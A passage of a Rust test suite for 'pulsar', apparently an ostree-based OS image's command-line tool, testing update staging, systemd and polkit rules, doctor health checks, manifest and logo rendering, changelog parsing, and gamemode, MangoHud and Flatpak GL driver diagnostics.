fn update_background_does_nothing_when_there_is_nothing_new_or_it_is_already_staged() {
    let mut t = T::new();
    t.stub_ostree(CHECK_STATUS);
    t.bg_env("sha256:aaa", "44.1");
    let Some(o) = t.bg_root() else { return };
    assert_eq!(o.status, 0, "{}", o.output);
    assert!(has(&o.output, "nothing to stage: current"));
    assert!(!has(&o.output, "upgrade"));
    t.stub_ostree(CHECK_STAGED);
    t.bg_env("sha256:bbb", "44.2");
    let Some(o) = t.bg_root() else { return };
    assert!(has(&o.output, "nothing to stage: staged"), "{}", o.output);
    assert!(!has(&o.output, "upgrade"));
}

// update --background exits 0 when the registry cannot be reached
#[test]
fn update_background_exits_0_when_the_registry_cannot_be_reached() {
    // The user unit reports "could not tell"; a laptop offline once a day
    // must not collect a failed system unit for it too.
    let mut t = T::new();
    t.stub_ostree(CHECK_STATUS);
    t.bg_env("sha256:bbb", "44.2");
    write_exec(&t.p("stub/skopeo"), "#!/bin/sh\nexit 1\n");
    let Some(o) = t.bg_root() else { return };
    assert_eq!(o.status, 0, "{}", o.output);
    assert!(has(&o.output, "could not tell"));
    assert!(!has(&o.output, "upgrade"));
}

// update --background needs root
#[test]
fn update_background_needs_root() {
    if uid() == 0 {
        pulsar_tests::skip("running as root");
        return;
    }
    let t = T::new();
    let o = t.run(&["update", "--background"]);
    assert_ne!(o.status, 0);
    assert!(has(&o.output, "needs root"));
}

// the update units stage and never reboot
#[test]
fn the_update_units_stage_and_never_reboot() {
    let d = "system_files/usr/lib/systemd/system";
    let auto = repo_file(&format!("{d}/pulsar-update-auto.service"));
    let stage = repo_file(&format!("{d}/pulsar-update-stage.service"));
    let timer = repo_file(&format!("{d}/pulsar-update-auto.timer"));
    let lines = |s: &str| s.split('\n').map(String::from).collect::<Vec<_>>();
    assert!(lines(&auto).iter().any(|l| l == "ExecStart=/usr/bin/pulsar update --background"));
    assert!(lines(&stage).iter().any(|l| l == "ExecStart=/usr/bin/pulsar update"));
    for l in lines(&auto).iter().chain(lines(&stage).iter()).filter(|l| l.starts_with("Exec")) {
        assert!(!l.contains("--apply") && !l.contains("reboot"), "{l}");
    }
    // awake time, so it never fires in the first seconds after a resume
    assert!(!lines(&timer).iter().any(|l| l.starts_with("OnCalendar=") || l.starts_with("Persistent=")));
    assert!(lines(&timer).iter().any(|l| l.starts_with("OnBootSec=")));
    assert!(lines(&auto).iter().any(|l| l == "CPUWeight=idle"));
}

// the update timer is enabled in the image and listed in the system preset
#[test]
fn the_update_timer_is_enabled_in_the_image_and_listed_in_the_system_preset() {
    let preset = repo_file("system_files/usr/lib/systemd/system-preset/50-pulsar.preset");
    let has_line = |l: &str| preset.split('\n').any(|p| p == l);
    assert!(has_line("enable pulsar-update-auto.timer"));
    let units = image_units("SYSTEM");
    assert!(units.iter().any(|u| u == "pulsar-update-auto.timer"));
    // and every system unit the image enables (the finish step, and any RUN
    // still enabling one itself) is in the preset
    let cf = repo_file("Containerfile");
    let mut all = units.clone();
    let mut rest = cf.as_str();
    while let Some(i) = rest.find("systemctl enable ") {
        let s = &rest[i + "systemctl enable ".len()..];
        let n: String = s.chars().take_while(|c| c.is_ascii_lowercase() || c.is_ascii_digit() || "@._-".contains(*c)).collect();
        if !n.is_empty() {
            all.push(n);
        }
        rest = s;
    }
    for u in all {
        assert!(has_line(&format!("enable {u}")), "{u} is enabled in the Containerfile but not in the system preset");
    }
}

// the update polkit rule lets an admin start exactly the stage unit
#[test]
fn the_update_polkit_rule_lets_an_admin_start_exactly_the_stage_unit() {
    let rule = repo_file("system_files/usr/share/polkit-1/rules.d/50-pulsar-update.rules");
    for s in [
        "\"org.freedesktop.systemd1.manage-units\"",
        "action.lookup(\"unit\") == \"pulsar-update-stage.service\"",
        "action.lookup(\"verb\") == \"start\"",
        "subject.isInGroup(\"wheel\")",
        "subject.active",
        "subject.local",
    ] {
        assert!(rule.contains(s), "{s}");
    }
    // one grant, and nothing wider than it
    assert_eq!(rule.split('\n').filter(|l| l.contains("polkit.Result.YES")).count(), 1);
    assert!(!rule.contains("indexOf") && !rule.contains("startsWith") && !rule.contains("match("));
}

// bats tags it node: the gates run node:: where node is (check's node
// container), and leave it out where it isn't
mod node {
    use super::*;

    // the Flatpak metadata rule: a local user refreshes the three metadata actions, active session or not; nothing else, nobody remote
    #[test]
    fn the_flatpak_metadata_rule_a_local_user_refreshes_the_three_metadata_actions_active_session_or_not_nothing_else_nobody_remote() {
        let t = T::new();
        if t.run_cmd(&[], &["sh", "-c", "command -v node"]).status != 0 {
            pulsar_tests::skip("no node here");
            return;
        }
        let rule = repo().join("system_files/usr/share/polkit-1/rules.d/50-pulsar-flatpak-metadata.rules");
        // the rule run as polkitd runs it: polkit.addRule, then each request
        let js = r#"
    const rules = [];
    const polkit = { addRule: f => rules.push(f), Result: { YES: "yes", NO: "no" } };
    eval(require("fs").readFileSync(process.argv[1], "utf8"));
    const ask = (id, local, active) => rules.map(f => f({ id }, { local, active, isInGroup: () => false })).find(r => r) || "-";
    for (const [id, local, active] of [
        ["org.freedesktop.Flatpak.metadata-update", true, false],
        ["org.freedesktop.Flatpak.appstream-update", true, false],
        ["org.freedesktop.Flatpak.update-remote", true, true],
        ["org.freedesktop.Flatpak.metadata-update", false, true],
        ["org.freedesktop.Flatpak.app-install", true, true],
        ["org.freedesktop.Flatpak.runtime-update", true, false],
        ["org.freedesktop.Flatpak.modify-repo", true, true],
    ]) console.log(ask(id, local, active));"#;
        let o = t.run_cmd(&[], &["node", "-e", js, &rule.to_string_lossy()]);
        assert_eq!(o.status, 0, "{}", o.output);
        assert_eq!(o.output.split('\n').collect::<Vec<_>>().join(" "), "yes yes yes - - - -", "{}", o.output);
    }
}

// update --check refuses rather than guess when the deployment is not container-native
#[test]
fn update_check_refuses_rather_than_guess_when_the_deployment_is_not_container_native() {
    let mut t = T::new();
    t.stub_ostree(CLEAN_STATUS);
    t.stub_skopeo("sha256:bbb", "44.2");
    let o = t.run(&["update", "--check"]);
    assert_eq!(o.status, 1, "{}", o.output);
    assert!(has(&o.output, "container-native"));
}

// update --check reports an unreachable registry rather than claiming up to date
#[test]
fn update_check_reports_an_unreachable_registry_rather_than_claiming_up_to_date() {
    let mut t = T::new();
    t.stub_ostree(CHECK_STATUS);
    let s = t.stub_dir();
    write_exec(&s.join("skopeo"), "#!/bin/sh\nexit 1\n");
    let o = t.run(&["update", "--check"]);
    assert_eq!(o.status, 1, "{}", o.output);
    assert!(!has(&o.output, "up to date"));
}

const CHECK_PINNED: &str = r#"{"deployments":[{"booted":true,"version":"44.1",
  "requested-packages":["1password"],
  "container-image-reference":"ostree-unverified-registry:ghcr.io/x/pulsar-nvidia@sha256:aaa",
  "container-image-reference-digest":"sha256:aaa"}]}"#;

// REGRESSION: update --check does not call a digest-pinned system up to date
#[test]
fn regression_update_check_does_not_call_a_digest_pinned_system_up_to_date() {
    let mut t = T::new();
    t.stub_ostree(CHECK_PINNED);
    t.stub_skopeo("sha256:aaa", "44.1");
    let o = t.run(&["update", "--check"]);
    assert_eq!(o.status, 1, "{}", o.output);
    assert!(!has(&o.output, "up to date"));
    assert!(has(&o.output, "rpm-ostree rebase ostree-unverified-registry:ghcr.io/x/pulsar-nvidia:latest"));
}

// update refuses a digest-pinned system rather than re-pull the same image
#[test]
fn update_refuses_a_digest_pinned_system_rather_than_re_pull_the_same_image() {
    let mut t = T::new();
    t.stub_ostree(CHECK_PINNED);
    let Some(o) = t.as_root(&["update"]) else { return };
    assert_ne!(o.status, 0);
    assert!(!has(&o.output, "bootc upgrade"));
    assert!(!has(&o.output, "rpm-ostree upgrade"));
    assert!(has(&o.output, "rpm-ostree rebase ostree-unverified-registry:ghcr.io/x/pulsar-nvidia:latest"), "{}", o.output);
}

fn check_obj(out: &str, id: &str) -> serde_json::Value {
    let v = json(out);
    v["checks"].as_array().cloned().unwrap_or_default().into_iter().find(|c| c["id"] == id).unwrap_or(serde_json::Value::Null)
}

// doctor fails a digest-pinned origin and names the fix
#[test]
fn doctor_fails_a_digest_pinned_origin_and_names_the_fix() {
    let mut t = T::new();
    t.stub_ostree(CHECK_PINNED);
    let o = t.run(&["doctor", "--json"]);
    let c = check_obj(&o.output, "origin");
    assert_eq!(c["status"], "fail");
    assert!(c["detail"].as_str().unwrap_or("").contains("ghcr.io/x/pulsar-nvidia:latest"));
}

// a tag-following origin is not mistaken for a pinned one
#[test]
fn a_tag_following_origin_is_not_mistaken_for_a_pinned_one() {
    let mut t = T::new();
    t.stub_ostree(CHECK_STATUS);
    let o = t.run(&["doctor", "--json"]);
    assert_eq!(check_status(&o.output, "origin"), "ok");
    t.stub_skopeo("sha256:aaa", "44.1");
    let o = t.run(&["update", "--check"]);
    assert_eq!(o.status, 0, "{}", o.output);
    assert!(has(&o.output, "up to date"));
}

// update refuses rather than guess when status is unreadable
#[test]
fn update_refuses_rather_than_guess_when_status_is_unreadable() {
    let mut t = T::new();
    t.stub_ostree("not json at all");
    let Some(o) = t.as_root(&["update"]) else { return };
    assert_ne!(o.status, 0);
    assert!(!has(&o.output, "bootc upgrade"));
    assert!(!has(&o.output, "rpm-ostree upgrade"));
}

// doctor produces valid json even off a Pulsar system
#[test]
fn doctor_produces_valid_json_even_off_a_pulsar_system() {
    let t = T::new();
    let o = t.run(&["doctor", "--json"]);
    // status may be 0 or 1 depending on the host; the contract is valid JSON
    let v = json(&o.output);
    assert!(v["checks"].is_array());
    assert!(v["ok"].is_boolean());
}

// doctor json marks every check with a known severity
#[test]
fn doctor_json_marks_every_check_with_a_known_severity() {
    let t = T::new();
    let o = t.run(&["doctor", "--json"]);
    let v = json(&o.output);
    for c in v["checks"].as_array().expect("checks") {
        assert!(c["status"] == "ok" || c["status"] == "warn" || c["status"] == "fail", "{c}");
    }
}

// doctor exit code agrees with the ok field
#[test]
fn doctor_exit_code_agrees_with_the_ok_field() {
    let t = T::new();
    let o = t.run(&["doctor", "--json"]);
    if json(&o.output)["ok"] == true {
        assert_eq!(o.status, 0);
    } else {
        assert_ne!(o.status, 0);
    }
}

// doctor does not claim greenboot is healthy when it is absent
#[test]
fn doctor_does_not_claim_greenboot_is_healthy_when_it_is_absent() {
    let t = T::new();
    let o = t.run(&["doctor", "--json"]);
    let c = check_obj(&o.output, "greenboot");
    if c["status"] == "ok" {
        assert!(!c["summary"].as_str().unwrap_or("").contains("not installed"));
    }
}

// manifest key column is measured from the longest key
#[test]
fn manifest_key_column_is_measured_from_the_longest_key() {
    let t = T::new();
    fs::write(t.get("PULSAR_MANIFEST"), "{\"image\":\"pulsar\",\"version\":\"1\",\"components\":{\"a\":\"x\",\"scheduler_btf\":\"malformed\"}}\n").unwrap();
    let o = t.run(&["manifest"]);
    assert_eq!(o.status, 0, "{}", o.output);
    // every value must start at the same column: awk's index($0,$2)
    let mut cols: Vec<usize> = o
        .output
        .split('\n')
        .map(|l| {
            let f: Vec<&str> = l.split_whitespace().collect();
            match f.get(1) {
                Some(s) => l.find(s).map(|i| i + 1).unwrap_or(0),
                None => 0,
            }
        })
        .collect();
    cols.sort();
    cols.dedup();
    assert_eq!(cols.len(), 1, "{:?}\n{}", cols, o.output);
}

// manifest survives a key longer than any built-in one
#[test]
fn manifest_survives_a_key_longer_than_any_built_in_one() {
    let t = T::new();
    fs::write(t.get("PULSAR_MANIFEST"), "{\"image\":\"pulsar\",\"components\":{\"an_absurdly_long_component_key\":\"v\"}}\n").unwrap();
    let o = t.run(&["manifest"]);
    assert_eq!(o.status, 0, "{}", o.output);
    // padded to the longest key + 2, so exactly two spaces here
    assert!(has(&o.output, "an_absurdly_long_component_key  v"));
}

// a corrupt manifest fails loudly instead of printing nothing
#[test]
fn a_corrupt_manifest_fails_loudly_instead_of_printing_nothing() {
    let t = T::new();
    fs::write(t.get("PULSAR_MANIFEST"), "not json at all\n").unwrap();
    let o = t.run(&["manifest"]);
    assert_ne!(o.status, 0);
}

const LOGO_ART: &str = "system_files/usr/share/pulsar/logo.ansi";

fn logo_plain() -> Vec<String> {
    let art = repo_file(LOGO_ART);
    strip_ansi(art.strip_suffix('\n').unwrap_or(&art)).split('\n').map(String::from).collect()
}

// every line of the shipped logo has the same visible width
#[test]
fn every_line_of_the_shipped_logo_has_the_same_visible_width() {
    let mut w: Vec<usize> = logo_plain().iter().map(|l| l.chars().count()).collect();
    w.sort();
    w.dedup();
    assert_eq!(w.len(), 1, "{w:?}");
}

// the logo is 7-bit ASCII, as a logo called ASCII should be
#[test]
fn the_logo_is_7_bit_ascii_as_a_logo_called_ascii_should_be() {
    for l in logo_plain() {
        assert!(l.bytes().all(|b| (0x20..=0x7e).contains(&b)), "{l:?}");
    }
}

// the logo carries no blank margin, in either direction
#[test]
fn the_logo_carries_no_blank_margin_in_either_direction() {
    let plain = logo_plain();
    let lead = plain.iter().map(|l| l.find(|c| c != ' ').unwrap_or(999)).min().unwrap_or(999);
    let trail = plain
        .iter()
        .map(|l| {
            let s = l.trim_end_matches(' ');
            if s.is_empty() {
                999
            } else {
                l.len() - s.len()
            }
        })
        .min()
        .unwrap_or(999);
    assert_eq!(lead, 0, "{lead} blank columns on the left");
    assert_eq!(trail, 0, "{trail} blank columns on the right");
    assert!(!plain.first().unwrap().replace(' ', "").is_empty(), "blank first row");
    assert!(!plain.last().unwrap().replace(' ', "").is_empty(), "blank last row");
}

// the logo is as tall as a readout, so the two end together
#[test]
fn the_logo_is_as_tall_as_a_readout_so_the_two_end_together() {
    assert_eq!(repo_file(LOGO_ART).matches('\n').count(), 19);
}

/// [[ line =~ ^.{38}[[:space:]][[:space:]]image ]]
fn art_then_image(line: &str) -> bool {
    let c: Vec<char> = line.chars().collect();
    c.len() >= 45 && c[38].is_whitespace() && c[39].is_whitespace() && c[40..45].iter().collect::<String>() == "image"
}

// the art is pasted at its own width, with no margin in between
#[test]
fn the_art_is_pasted_at_its_own_width_with_no_margin_in_between() {
    let t = T::new();
    let line = t.manifest_first_line("200");
    assert!(art_then_image(&line), "not 38 columns of art: {line}");
}

// a terminal too narrow for the art gets the readout alone
#[test]
fn a_terminal_too_narrow_for_the_art_gets_the_readout_alone() {
    let t = T::new();
    let line = t.manifest_first_line("40");
    let ok = line.starts_with("image") && line.chars().nth(5).map(|c| c.is_whitespace()).unwrap_or(false);
    assert!(ok, "art drawn at 40 columns: {line}");
}

// the trimmed mark is drawn on terminals the untrimmed one lost
#[test]
fn the_trimmed_mark_is_drawn_on_terminals_the_untrimmed_one_lost() {
    let t = T::new();
    let line = t.manifest_first_line("80");
    assert!(art_then_image(&line), "no art at 80 columns: {line}");
}

// manifest draws the logo when asked and omits it when told not to
#[test]
fn manifest_draws_the_logo_when_asked_and_omits_it_when_told_not_to() {
    let mut t = T::new();
    let logo = repo().join(LOGO_ART).to_string_lossy().into_owned();
    t.set("PULSAR_LOGO", &logo);
    let o = t.run_env(&[("LOGO", "always")], &["manifest"]);
    assert_eq!(o.status, 0, "{}", o.output);
    assert!(o.output.contains('\x1b'));
    let o = t.run_env(&[("LOGO", "never")], &["manifest"]);
    assert_eq!(o.status, 0, "{}", o.output);
    assert!(!o.output.contains('\x1b'));
}

// the logo never appears in piped output
#[test]
fn the_logo_never_appears_in_piped_output() {
    let mut t = T::new();
    let logo = repo().join(LOGO_ART).to_string_lossy().into_owned();
    t.set("PULSAR_LOGO", &logo);
    let o = t.run(&["manifest"]);
    assert!(!o.output.contains('\x1b'));
    // every line must start with a manifest key, not with art
    for line in o.output.split('\n') {
        let key: String = line.chars().take_while(|c| c.is_ascii_lowercase() || *c == '_').collect();
        let ok = !key.is_empty() && line[key.len()..].chars().next().map(|c| c.is_whitespace()).unwrap_or(false);
        assert!(ok, "not a key row: {line}");
    }
}

// commands that take no arguments reject them
#[test]
fn commands_that_take_no_arguments_reject_them() {
    let t = T::new();
    let o = t.run(&["doctor", "tomorrow"]);
    assert_ne!(o.status, 0);
    assert!(has(&o.output, "no such check: tomorrow"), "{}", o.output);
    let o = t.run(&["manifest", "extra"]);
    assert_ne!(o.status, 0);
    assert!(has(&o.output, "takes no arguments"));
    // a recipe with a stray argument does not run
    let o = t.run(&["setup", "devbox", "extra"]);
    assert_ne!(o.status, 0);
    assert!(has(&o.output, "takes no arguments"));
}

/// the manifest's changelog_url pointed at a file of the case's
fn changelog_at(t: &T, body: &str) {
    let cl = t.p("cl.json");
    fs::write(&cl, body).unwrap();
    let mp = t.get("PULSAR_MANIFEST");
    let mut m = json(&read(std::path::Path::new(&mp)));
    m["changelog_url"] = serde_json::Value::String(format!("file://{}", cl.to_string_lossy()));
    fs::write(&mp, serde_json::to_string_pretty(&m).unwrap()).unwrap();
}

// changelog renders a baseline as a baseline, not as zero changes
#[test]
fn changelog_renders_a_baseline_as_a_baseline_not_as_zero_changes() {
    let t = T::new();
    changelog_at(&t, r#"{"baseline":true,"generated":"2026-08-05T00:00:00Z"}"#);
    let o = t.run(&["changelog"]);
    assert_eq!(o.status, 0, "{}", o.output);
    assert!(has(&o.output, "first build"));
    assert!(!has(&o.output, "0 upgraded"));
}

// changelog marks a downgrade instead of blending it into upgrades
#[test]
fn changelog_marks_a_downgrade_instead_of_blending_it_into_upgrades() {
    let t = T::new();
    changelog_at(
        &t,
        r#"{"generated":"2026-08-05T00:00:00Z",
 "summary":{"added":0,"removed":0,"upgraded":1,"downgraded":1,"changed":0},
 "changed":[{"name":"up","from":"1","to":"2","direction":"upgraded"},
            {"name":"down","from":"2","to":"1","direction":"downgraded"}],
 "added":[],"removed":[]}
"#,
    );
    let o = t.run(&["changelog"]);
    assert_eq!(o.status, 0, "{}", o.output);
    assert!(has(&o.output, "~ up"));
    assert!(has(&o.output, "! down"));
}

// changelog dies cleanly when the url serves something else
#[test]
fn changelog_dies_cleanly_when_the_url_serves_something_else() {
    let t = T::new();
    changelog_at(&t, "this is a captive portal, honest");
    let o = t.run(&["changelog"]);
    assert_ne!(o.status, 0);
    assert!(has(&o.output, "not a changelog"), "{}", o.output);
}

// setup recipes refuse to run as root
#[test]
fn setup_recipes_refuse_to_run_as_root() {
    if uid() != 0 {
        pulsar_tests::skip("meaningful only as root");
        return;
    }
    let t = T::new();
    let o = t.run(&["setup", "quadlet"]);
    assert_ne!(o.status, 0);
    assert!(has(&o.output, "configures your session, so run it without sudo"));
}

// doctor: gamemode enrolled and live in this session is ok
#[test]
fn doctor_gamemode_enrolled_and_live_in_this_session_is_ok() {
    let mut t = T::new();
    t.stub_gamemode_env("proto wheel gamemode", "proto wheel gamemode");
    let o = t.check_of(&[], "gamemode");
    assert!(o.starts_with("ok"), "{o}");
    assert!(has(&o, "renice=10 available"), "{o}");
}

// doctor: enrolled but the session predates it is a warning, not ok
#[test]
fn doctor_enrolled_but_the_session_predates_it_is_a_warning_not_ok() {
    let mut t = T::new();
    t.stub_gamemode_env("proto wheel gamemode", "proto wheel");
    let o = t.check_of(&[], "gamemode");
    assert!(o.starts_with("warn"), "{o}");
    assert!(has(&o, "predates it"));
    assert!(has(&o, "next login"));
}

// doctor: an unenrolled account names the command that fixes it
#[test]
fn doctor_an_unenrolled_account_names_the_command_that_fixes_it() {
    let mut t = T::new();
    t.stub_gamemode_env("proto wheel", "proto wheel");
    let o = t.check_of(&[], "gamemode");
    assert!(o.starts_with("warn"), "{o}");
    assert!(has(&o, "not in the gamemode group"));
    assert!(has(&o, "pulsar setup gamemode"));
}

// doctor: a missing nice grant is reported as inert, not as unenrolled
#[test]
fn doctor_a_missing_nice_grant_is_reported_as_inert_not_as_unenrolled() {
    let mut t = T::new();
    t.stub_gamemode_env("proto wheel gamemode", "proto wheel gamemode");
    fs::remove_file(format!("{}/10-gamemode.conf", t.get("PULSAR_LIMITS_DIR"))).unwrap();
    let o = t.check_of(&[], "gamemode");
    assert!(o.starts_with("warn"), "{o}");
    assert!(has(&o, "nice grant"));
    assert!(has(&o, "inert"));
}

// doctor: a missing gamemode group is reported as inert
#[test]
fn doctor_a_missing_gamemode_group_is_reported_as_inert() {
    let mut t = T::new();
    t.set("GM_GROUP_EXISTS", "0");
    t.stub_gamemode_env("proto wheel", "proto wheel");
    let o = t.check_of(&[], "gamemode");
    assert!(o.starts_with("warn"), "{o}");
    assert!(has(&o, "no 'gamemode' group"));
}

// doctor: renice=0 means membership is irrelevant and is not warned about
#[test]
fn doctor_renice_0_means_membership_is_irrelevant_and_is_not_warned_about() {
    let mut t = T::new();
    t.stub_gamemode_env("proto wheel", "proto wheel");
    fs::write(t.get("PULSAR_GAMEMODE_INI"), "[general]\nrenice=0\n").unwrap();
    let o = t.check_of(&[], "gamemode");
    assert!(o.starts_with("ok"), "{o}");
    assert!(has(&o, "not requested"));
}

// doctor: gamemode reads renice the way gamemoded does, the user's files last
#[test]
fn doctor_gamemode_reads_renice_the_way_gamemoded_does_the_users_files_last() {
    let mut t = T::new();
    t.stub_gamemode_env("proto wheel", "proto wheel");
    let home = t.get("GM_HOME");
    // /etc asks for 10 over the package's 0: an unenrolled account is news
    let o = t.check_of(&[], "gamemode");
    assert!(glob("warn*not in the gamemode group*", &o), "{o}");
    // the user's ~/.config/gamemode.ini sets it back to 0: nothing to warn about
    fs::write(format!("{home}/.config/gamemode.ini"), "[general]\nrenice=0\n").unwrap();
    let o = t.check_of(&[], "gamemode");
    assert!(o.starts_with(&format!("ok gamemode present; renice not requested (renice=0 in {home}/.config/gamemode.ini)")), "{o}");
    // $XDG_CONFIG_HOME replaces ~/.config, it is not read beside it
    let xdg = t.ps("xdg");
    fs::create_dir_all(&xdg).unwrap();
    fs::write(format!("{xdg}/gamemode.ini"), "[general]\nrenice = 5 ; the user wants less\n").unwrap();
    let o = t.check_of(&[("XDG_CONFIG_HOME", &xdg)], "gamemode");
    assert!(glob("warn*renice=5 does nothing*", &o), "{o}");
    // gamemoded's working directory, the home, is read last
    fs::write(format!("{home}/gamemode.ini"), "[general]\nrenice=0\n").unwrap();
    let o = t.check_of(&[("XDG_CONFIG_HOME", &xdg)], "gamemode");
    assert!(o.starts_with("ok") && o.contains(&format!("renice=0 in {home}/gamemode.ini")), "{o}");
}

// doctor: a renice gamemoded would not use does not count
#[test]
fn doctor_a_renice_gamemoded_would_not_use_does_not_count() {
    let mut t = T::new();
    t.stub_gamemode_env("proto wheel", "proto wheel");
    let home = t.get("GM_HOME");
    // outside [general], commented out, or not a number: /etc's 10 stands
    fs::write(format!("{home}/.config/gamemode.ini"), "[filter]\nrenice=0\n[general]\n;renice=0\n#renice=0\nrenice=zero\n").unwrap();
    let o = t.check_of(&[], "gamemode");
    assert!(glob("warn*renice=10 does nothing*", &o), "{o}");
    // out of range: gamemoded drops it
    fs::write(format!("{home}/.config/gamemode.ini"), "[general]\nrenice=25\n").unwrap();
    let o = t.check_of(&[], "gamemode");
    assert!(
        o.starts_with(&format!("warn renice=25 in {home}/.config/gamemode.ini is outside 1 to 20, so gamemode ignores it")),
        "{o}"
    );
}

// doctor: gamemode's iGPU detail is the threshold gamemoded will use
#[test]
fn doctor_gamemodes_igpu_detail_is_the_threshold_gamemoded_will_use() {
    let mut t = T::new();
    t.stub_gamemode_env("proto wheel gamemode", "proto wheel gamemode");
    let home = t.get("GM_HOME");
    let ini = t.get("PULSAR_GAMEMODE_INI");
    let o = t.check_of(&[], "gamemode");
    assert!(o.starts_with("ok") && o.ends_with(&format!("iGPU governor switch off (igpu_power_threshold=-1 in {ini})")), "{o}");
    fs::write(format!("{home}/.config/gamemode.ini"), "[general]\nigpu_power_threshold=0.5\n").unwrap();
    let o = t.check_of(&[], "gamemode");
    assert!(
        o.starts_with("ok") && o.ends_with(&format!("iGPU governor switch on (igpu_power_threshold=0.5 in {home}/.config/gamemode.ini)")),
        "{o}"
    );
    let _ = fs::remove_file(format!("{home}/.config/gamemode.ini"));
    let _ = fs::remove_file(t.get("PULSAR_GAMEMODE_DEFAULT_INI"));
    fs::write(&ini, "[general]\nrenice=10\n").unwrap();
    let o = t.check_of(&[], "gamemode");
    assert!(o.starts_with("ok") && o.ends_with("iGPU governor switch on (igpu_power_threshold=0.3, gamemode's default)"), "{o}");
}

// doctor: under sudo, gamemode reads the human account's own gamemode.ini
#[test]
fn doctor_under_sudo_gamemode_reads_the_human_accounts_own_gamemode_ini() {
    let mut t = T::new();
    t.stub_gamemode_env("proto wheel", "root");
    let roothome = t.ps("roothome");
    t.set("SUDO_USER", "proto");
    t.set("HOME", &roothome);
    fs::create_dir_all(format!("{roothome}/.config")).unwrap();
    fs::write(format!("{}/.config/gamemode.ini", t.get("GM_HOME")), "[general]\nrenice=0\n").unwrap();
    let o = t.check_of(&[], "gamemode");
    assert!(glob("ok*renice not requested*", &o), "{o}");
}

// doctor: under sudo the human account is checked, not root
#[test]
fn doctor_under_sudo_the_human_account_is_checked_not_root() {
    let mut t = T::new();
    t.stub_gamemode_env("proto wheel gamemode", "root");
    t.set("SUDO_USER", "proto");
    let o = t.check_of(&[], "gamemode");
    assert!(o.starts_with("ok"), "{o}");
}

// doctor: gamemode never fails the exit code, it only warns
#[test]
fn doctor_gamemode_never_fails_the_exit_code_it_only_warns() {
    let mut t = T::new();
    t.stub_gamemode_env("proto wheel", "proto wheel");
    let o = t.check_of(&[], "gamemode");
    assert!(o.starts_with("warn"), "{o}");
    // the warning is present, and the exit code is still clean
    let o = t.run(&["doctor", "--json"]);
    assert_eq!(o.status, 0, "{}", o.output);
}

// doctor: mangohud layer matching Steam's runtime is ok
#[test]
fn doctor_mangohud_layer_matching_steams_runtime_is_ok() {
    let mut t = T::new();
    t.stub_mangohud("25.08", "25.08", "25.08");
    let o = t.check_of(&[], "mangohud");
    assert!(o.starts_with("ok"), "{o}");
    assert!(has(&o, "25.08 matches"));
}

// doctor: a rotted pin is reported as invisible, with the branch to move to
#[test]
fn doctor_a_rotted_pin_is_reported_as_invisible_with_the_branch_to_move_to() {
    let mut t = T::new();
    t.stub_mangohud("25.08", "26.08", "25.08");
    let o = t.check_of(&[], "mangohud");
    assert!(o.starts_with("warn"), "{o}");
    assert!(has(&o, "Steam runs on 26.08"));
    assert!(has(&o, "org.freedesktop.Platform.VulkanLayer.MangoHud//26.08"));
    assert!(has(&o, "26.08"));
}

// doctor: a drifted pin still covered by an installed branch warns early
#[test]
fn doctor_a_drifted_pin_still_covered_by_an_installed_branch_warns_early() {
    let mut t = T::new();
    t.stub_mangohud("25.08 26.08", "26.08", "25.08");
    let o = t.check_of(&[], "mangohud");
    assert!(o.starts_with("warn"), "{o}");
    assert!(has(&o, "pins //25.08"));
    assert!(has(&o, "flatpaks.list moves to //26.08"));
}

// doctor: a missing layer names the command that installs it
#[test]
fn doctor_a_missing_layer_names_the_command_that_installs_it() {
    let mut t = T::new();
    t.stub_mangohud("", "25.08", "25.08");
    let o = t.check_of(&[], "mangohud");
    assert!(o.starts_with("warn"), "{o}");
    assert!(has(&o, "not installed"));
    assert!(has(&o, "flatpak install flathub"));
    assert!(has(&o, "//25.08"));
}

// doctor: no Steam means there is nothing to be out of step with
#[test]
fn doctor_no_steam_means_there_is_nothing_to_be_out_of_step_with() {
    let mut t = T::new();
    t.stub_mangohud("25.08", "", "25.08");
    let o = t.check_of(&[], "mangohud");
    assert!(o.starts_with("ok"), "{o}");
    assert!(has(&o, "no Steam"));
}

// doctor: a list with no MangoHud entry is not a finding
#[test]
fn doctor_a_list_with_no_mangohud_entry_is_not_a_finding() {
    let mut t = T::new();
    t.stub_mangohud("", "25.08", "");
    let o = t.check_of(&[], "mangohud");
    assert!(o.starts_with("ok"), "{o}");
    assert!(has(&o, "not in the defaults"));
}

// doctor: a commented-out entry is not read as a pin
#[test]
fn doctor_a_commented_out_entry_is_not_read_as_a_pin() {
    let mut t = T::new();
    t.stub_mangohud("25.08", "25.08", "25.08");
    let o = t.check_of(&[], "mangohud");
    assert!(!has(&o, "99.99"));
    assert!(o.starts_with("ok"), "{o}");
}

// doctor: mangohud never fails the exit code, it only warns
#[test]
fn doctor_mangohud_never_fails_the_exit_code_it_only_warns() {
    let mut t = T::new();
    t.stub_mangohud("", "25.08", "25.08");
    let o = t.check_of(&[], "mangohud");
    assert!(o.starts_with("warn"), "{o}");
    let o = t.run(&["doctor", "--json"]);
    assert_eq!(o.status, 0, "{}", o.output);
}

const GL_DEF: &str = "org.freedesktop.Platform.GL.default=d1";
const GL32_DEF: &str = "org.freedesktop.Platform.GL32.default=d2";
const GL_NV: &str = "org.freedesktop.Platform.GL.nvidia-615-71-09";
const GL32_NV: &str = "org.freedesktop.Platform.GL32.nvidia-615-71-09";

// doctor: an app holding the live extension is ok
#[test]
fn doctor_an_app_holding_the_live_extension_is_ok() {
    let mut t = T::new();
    t.stub_gl(GL_NV);
    t.deploy("GL", "c1");
    t.instance("1", "com.discordapp.Discord", &[GL_DEF, &format!("{GL_NV}=c1")]);
    let o = t.check_of(&[], "flatpak-gl");
    assert!(o.starts_with("ok"), "{o}");
}

// REGRESSION: an app that started before the extension landed is stale
#[test]
fn regression_an_app_that_started_before_the_extension_landed_is_stale() {
    let mut t = T::new();
    t.stub_gl(GL_NV);
    t.deploy("GL", "c1");
    t.instance("1", "com.valvesoftware.Steam", &[GL_DEF]);
    let o = t.check_of(&[], "flatpak-gl");
    assert!(o.starts_with("warn"), "{o}");
    assert!(has(&o, "Steam started without the NVIDIA 615.71.09 driver"));
    assert!(has(&o, "quit fully and reopen"));
}

// REGRESSION: an app holding a redeployed-and-deleted commit is stale
#[test]
fn regression_an_app_holding_a_redeployed_and_deleted_commit_is_stale() {
    let mut t = T::new();
    t.stub_gl(GL_NV);
    t.deploy("GL", "c2");
    t.instance("1", "com.valvesoftware.Steam", &[GL_DEF, &format!("{GL_NV}=c1")]);
    let o = t.check_of(&[], "flatpak-gl");
    assert!(o.starts_with("warn"), "{o}");
    assert!(has(&o, "Steam"));
}

// doctor: a multiarch app is held to GL32 as well
#[test]
